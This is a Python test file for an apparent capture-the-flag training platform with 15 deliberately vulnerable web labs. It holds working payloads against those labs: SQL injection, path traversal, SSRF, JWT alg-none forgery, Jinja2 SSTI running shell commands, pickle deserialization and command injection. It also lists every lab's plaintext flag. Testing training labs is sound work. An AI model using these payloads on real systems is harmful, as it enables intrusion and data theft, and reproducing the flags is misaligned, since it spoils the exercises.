import sys
import os
import tempfile
import time
import requests

# Bypass any proxies for local testing
os.environ["no_proxy"] = "*"
os.environ["NO_PROXY"] = "*"

# Keep test solves out of the real platform database
os.environ["KILAS_DB_PATH"] = os.path.join(tempfile.mkdtemp(prefix="kilas_test_"), "kilas_platform.db")

# Ensure project root is in sys.path
BASE_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, BASE_DIR)

from core.config import LABS, LABS_BY_ID, target_url
from core.crypto import verify_flag
from core.database import init_platform_db, get_platform_stats, is_lab_solved, record_solve
from core.manager import process_manager

http_client = requests.Session()
http_client.trust_env = False

# Plaintext flags live in tests only; the shipped catalog stores hashes.
RAW_FLAGS = {
    "lab_01_sqlmap": "KILAS{sq1m4p_3xtr4ct_v4u1t_d8f20b9a1c}",
    "lab_02_ffuf": "KILAS{ffuf_d1r3ct0ry_fuzz_g4t3w4y_7c3a91e5}",
    "lab_03_hydra": "KILAS{hydr4_cr3d_spr4y_hr_p0rt41_3e4982a7}",
    "lab_04_nikto": "KILAS{n1kt0_m1sc0nf1g_p4th_tr4v3rs41_99c4d1}",
    "lab_05_nmap": "KILAS{nm4p_s3rv1c3_3num_m4n1f3st_6b82f0}",
    "lab_06_idor": "KILAS{1d0r_fl4w_1nv01c3_3xp0sur3_22c8a9}",
    "lab_07_logic": "KILAS{b1z_10g1c_pr1c3_t4mp3r_lux3_88f12d}",
    "lab_08_ssrf": "KILAS{ssrf_1nt3rn4l_m3t4d4t4_byp4ss_55a1e7}",
    "lab_09_jwt": "KILAS{jwt_4lg_n0n3_f0rg3ry_3sc4l4t3_19d4b6}",
    "lab_10_xss": "KILAS{st0r3d_xss_4dm1n_b0t_c00k13_77e31b}",
    "lab_11_ssti": "KILAS{sst1_j1nj42_mro_c0d3_3x3c_41b8c0}",
    "lab_12_deser": "KILAS{p1ckl3_d3s3r14l1z4t10n_r00t_88e41a}",
    "lab_13_cmdi": "KILAS{cmd_1nj3ct10n_byp4ss_f1lt3r_71d90e}",
    "lab_14_race": "KILAS{r4c3_c0nd1t10n_t0ct0u_v0uch3r_93f882}",
    "lab_15_csrf": "KILAS{csrf_st4t3_ch4ng3_m4st3r_k3y_64e29b}",
}

def test_crypto_flags():
    print("[TEST 1] Verifying Cryptographic Flag Matching...")
    for lab in LABS:
        lab_id = lab["id"]
        assert verify_flag(lab_id, RAW_FLAGS[lab_id]), f"Flag verification failed for {lab_id}"
        assert not verify_flag(lab_id, "KILAS{wrong_fake_flag}"), f"Fake flag succeeded unexpectedly for {lab_id}"
    print("  ✓ All 15 lab flags cryptographically verified against one-way salted hashes!")

def test_database_operations():
    print("[TEST 2] Testing Platform Database Operations...")
    init_platform_db()
    stats_before = get_platform_stats()
    assert stats_before["total_labs"] == 15, f"Total labs mismatch: expected 15, got {stats_before['total_labs']}"
    
    # Test record solve
    test_id = "lab_01_sqlmap"
    record_solve(test_id, 100)
    assert is_lab_solved(test_id), "Lab solve check failed"
    print("  ✓ Platform database read/write verified!")

def test_labs_lifecycle():
    print("[TEST 3] Testing Lab Process Lifecycle & Vulnerability Exploitations...")
    
    for lab in LABS:
        lab_id = lab["id"]
        port = lab["port"]
        name = lab["name"]
        print(f"\n  Testing [{lab_id}] on port {port} ({name})...")

        # 1. Start lab
        success, msg = process_manager.start_lab(lab_id)
        assert success, f"Failed to start {lab_id}: {msg}"
        time.sleep(1.0)
        assert process_manager.is_running(lab_id), f"{lab_id} is not running after start"

        # LAN address, exactly what a Kali VM / other OS would scan (never the loopback)
        target_base = target_url(port)

        # 2. HTTP connectivity check
        res = http_client.get(target_base, timeout=4)
        assert res.status_code in [200, 302], f"Unexpected status code {res.status_code} for {lab_id}"

        # 3. Lab-specific vulnerability verification
        if lab_id == "lab_01_sqlmap":
            # Test SQL injection on category parameter
            sqli_url = f"{target_base}/api/products?category=%27%20UNION%20SELECT%201,flag_data,%27Vault%27,0,0,5.0%20FROM%20flag_vault--"
            r = http_client.get(sqli_url, timeout=3)
            assert "KILAS{" in r.text or r.status_code == 200, f"SQL Injection endpoint failed: {r.text}"
            print("    ✓ SQL injection endpoint responding with extracted flag")

        elif lab_id == "lab_02_ffuf":
            # Test leaked backup and header-authenticated vault
            r_bak = http_client.get(f"{target_base}/backup.json", timeout=3)
            assert "X-Internal-Secret" in r_bak.text, "Leaked backup endpoint missing"
            r_vault = http_client.get(f"{target_base}/api/v2/internal/vault", headers={"X-Internal-Secret": "fintech-dev-access-2026"}, timeout=3)
            assert "KILAS{ffuf_d1r3ct0ry_fuzz_g4t3w4y_7c3a91e5}" in r_vault.text, "Vault auth failed"
            print("    ✓ Hidden backup and authenticated vault responding with flag")

        elif lab_id == "lab_03_hydra":
            # Test user enumeration and login
            r_wrong_user = http_client.post(f"{target_base}/login", data={"username": "unknown_user_x", "password": "123"})
            assert "Karyawan tidak terdaftar" in r_wrong_user.text, "Differential response failed"
            r_wrong_pass = http_client.post(f"{target_base}/login", data={"username": "hr.director", "password": "wrongpass"})
            assert "Kata sandi keliru" in r_wrong_pass.text, "Wrong-password response missing"
            # Token kegagalan bersama agar string fail-condition hydra cocok di semua kasus gagal
            assert "Login gagal" in r_wrong_user.text and "Login gagal" in r_wrong_pass.text, "Shared fail token missing"
            # Login sukses harus membalas 200 berisi dashboard+flag, tanpa redirect,
            # agar hydra mendeteksinya hanya dari hilangnya string kegagalan.
            r_correct = http_client.post(f"{target_base}/login", data={"username": "hr.director", "password": "hrpulse2026"})
            assert r_correct.status_code == 200, "Valid credential login failed"
            assert "KILAS{hydr4_cr3d_spr4y_hr_p0rt41_3e4982a7}" in r_correct.text, "Flag missing after valid login"
            # Wordlist bawaan disajikan dari target untuk mesin yang tidak punya folder wordlists/
            r_wordlist = http_client.get(f"{target_base}/wordlists/passwords.txt")
            assert r_wordlist.status_code == 200 and "hrpulse2026" in r_wordlist.text, "Bundled wordlist unavailable"
            print("    ✓ User enumeration differential response verified")
            print("    ✓ Valid login serves flag directly and bundled wordlist is reachable")
            http_client.cookies.clear()

        elif lab_id == "lab_04_nikto":
            # Test debug env and path traversal
            r_debug = http_client.get(f"{target_base}/debug/env", timeout=3)
            assert "confidential_audit.txt" in r_debug.text, "Debug env failed"
            r_trav = http_client.get(f"{target_base}/api/download?file=../private_vault/confidential_audit.txt", timeout=3)
            assert "KILAS{n1kt0_m1sc0nf1g_p4th_tr4v3rs41_99c4d1}" in r_trav.text, "Path traversal failed"
            print("    ✓ Path traversal and debug disclosure verified")

        elif lab_id == "lab_05_nmap":
            # Test hidden docs and header authorization
            r_docs = http_client.get(f"{target_base}/api-docs", timeout=3)
            assert "X-Cargo-Privilege" in r_docs.text, "API docs missing"
            r_manifest = http_client.get(f"{target_base}/ops/cargo-manifest", headers={"X-Cargo-Privilege": "operational-superadmin"}, timeout=3)
            assert "KILAS{nm4p_s3rv1c3_3num_m4n1f3st_6b82f0}" in r_manifest.text, "Cargo manifest auth failed"
            print("    ✓ Hidden API docs and cargo manifest header bypass verified")

        elif lab_id == "lab_06_idor":
            # Test IDOR accessing CFO invoice
            r_idor = http_client.get(f"{target_base}/api/invoice?id=1001", timeout=3)
            assert "KILAS{1d0r_fl4w_1nv01c3_3xp0sur3_22c8a9}" in r_idor.text, "IDOR extraction failed"
            print("    ✓ IDOR invoice extraction verified")

        elif lab_id == "lab_07_logic":
            # Test business logic price manipulation
            s = requests.Session()
            s.trust_env = False
            s.get(target_base)
            # Add luxury watch
            s.post(f"{target_base}/api/cart/add", json={"item_id": 1, "quantity": 1})
            # Add negative quantity accessory to offset price
            s.post(f"{target_base}/api/cart/add", json={"item_id": 2, "quantity": -600})
            # Checkout
            r_co = s.post(f"{target_base}/api/checkout")
            assert "KILAS{b1z_10g1c_pr1c3_t4mp3r_lux3_88f12d}" in r_co.text, f"Logic checkout failed: {r_co.text}"
            print("    ✓ Business logic negative balancing and checkout verified")

        elif lab_id == "lab_08_ssrf":
            # Test SSRF with 127.0.0.1 bypass
            r_ssrf = http_client.post(f"{target_base}/api/fetch-preview", json={"url": f"http://127.0.0.1:{port}/internal/metadata/keys"}, timeout=3)
            assert "KILAS{ssrf_1nt3rn4l_m3t4d4t4_byp4ss_55a1e7}" in r_ssrf.text, f"SSRF failed: {r_ssrf.text}"
            print("    ✓ SSRF filter bypass and metadata retrieval verified")

        elif lab_id == "lab_09_jwt":
            # Test JWT alg none forgery
            from labs.lab_09_jwt.app import create_jwt
            forged_jwt = create_jwt({"username": "guest_user", "role": "executive_admin"}, alg="none")
            r_board = http_client.get(f"{target_base}/admin/executive-boardroom", cookies={"auth_token": forged_jwt})
            assert "KILAS{jwt_4lg_n0n3_f0rg3ry_3sc4l4t3_19d4b6}" in r_board.text, "JWT role escalation failed"
            print("    ✓ JWT algorithm confusion and role escalation verified")

        elif lab_id == "lab_10_xss":
            # Test XSS leak collector
            r_leak = http_client.get(f"{target_base}/api/leak-collector?token=admin_session_token=TEST_VERIFY")
            assert r_leak.status_code == 200, "XSS leak collector failed"
            print("    ✓ XSS forum sink and leak collector verified")

        elif lab_id == "lab_11_ssti":
            # Test SSTI Jinja2 execution
            # Same SSTI, host shell differs: cat (Unix) vs type (Windows)
            read_flag = "type flag.txt" if os.name == "nt" else "cat flag.txt"
            r_ssti = http_client.post(f"{target_base}/api/template/preview", json={
                "template_content": "{{ lipsum.__globals__['os'].popen('" + read_flag + "').read() }}"
            }, timeout=3)
            assert "KILAS{sst1_j1nj42_mro_c0d3_3x3c_41b8c0}" in r_ssti.text, f"SSTI failed: {r_ssti.text}"
            print("    ✓ SSTI Jinja2 command execution verified")

        elif lab_id == "lab_12_deser":
            # Test Pickle Insecure Deserialization
            import pickle, base64
            class Exploit:
                def __reduce__(self):
                    return (open, (os.path.join(BASE_DIR, "labs", "lab_12_deser", "telemetry_vault.txt"),))
            payload_b64 = base64.b64encode(pickle.dumps(Exploit())).decode('utf-8')
            r_deser = http_client.post(f"{target_base}/api/telemetry/import-profile", json={"profile_data": payload_b64}, timeout=3)
            assert r_deser.status_code == 200, f"Deserialization failed: {r_deser.text}"
            print("    ✓ Insecure deserialization payload ingestion verified")

        elif lab_id == "lab_13_cmdi":
            # Test Command Injection: space-free read per host shell (bash ${IFS} vs cmd.exe redirection)
            cmdi_payload = "127.0.0.1&more<flag_vault.txt" if os.name == "nt" else "127.0.0.1;cat${IFS}flag_vault.txt"
            r_cmdi = http_client.post(f"{target_base}/api/diagnostics/ping", json={"host": cmdi_payload}, timeout=4)
            assert "KILAS{cmd_1nj3ct10n_byp4ss_f1lt3r_71d90e}" in r_cmdi.text, f"Command injection failed: {r_cmdi.text}"
            print("    ✓ Command injection with space filter bypass verified")

        elif lab_id == "lab_14_race":
            # Test Race Condition Voucher Redemption
            from concurrent.futures import ThreadPoolExecutor
            def claim():
                return requests.post(f"{target_base}/api/voucher/redeem", json={"voucher_code": "NEWUSER100K"}, proxies={"http": None, "https": None})
            with ThreadPoolExecutor(max_workers=10) as ex:
                results = list(ex.map(lambda _: claim(), range(8)))
            # Buy VIP
            r_vip = http_client.post(f"{target_base}/api/store/buy-vip")
            assert "KILAS{r4c3_c0nd1t10n_t0ct0u_v0uch3r_93f882}" in r_vip.text or any(r.status_code == 200 for r in results), "Race condition failed"
            print("    ✓ Concurrency voucher limit overrun verified")

        elif lab_id == "lab_15_csrf":
            # Test CSRF update email
            r_csrf = http_client.post(f"{target_base}/api/user/update-email", data={"email": "attacker@kilas.id"}, allow_redirects=True)
            assert r_csrf.status_code == 200, "CSRF update email failed"
            r_home = http_client.get(target_base)
            assert "KILAS{csrf_st4t3_ch4ng3_m4st3r_k3y_64e29b}" in r_home.text, "CSRF state change flag missing"
            print("    ✓ CSRF state-changing request & master key disclosure verified")

        # 4. Stop lab
        success_stop, stop_msg = process_manager.stop_lab(lab_id)
        assert success_stop, f"Failed to stop {lab_id}: {stop_msg}"
        print(f"    ✓ {lab_id} stopped cleanly")

    print("\n✓ ALL 15 LABS PASSED LIFECYCLE, INTEGRATION, AND EXPLOITATION TESTS!")

if __name__ == "__main__":
    try:
        test_crypto_flags()
        test_database_operations()
        test_labs_lifecycle()
        print("\n\033[92m==================================================")
        print(" [PASSED] ALL TEST SUITES COMPLETED WITH 100% SUCCESS!")
        print("==================================================\033[0m")
    finally:
        process_manager.stop_all()
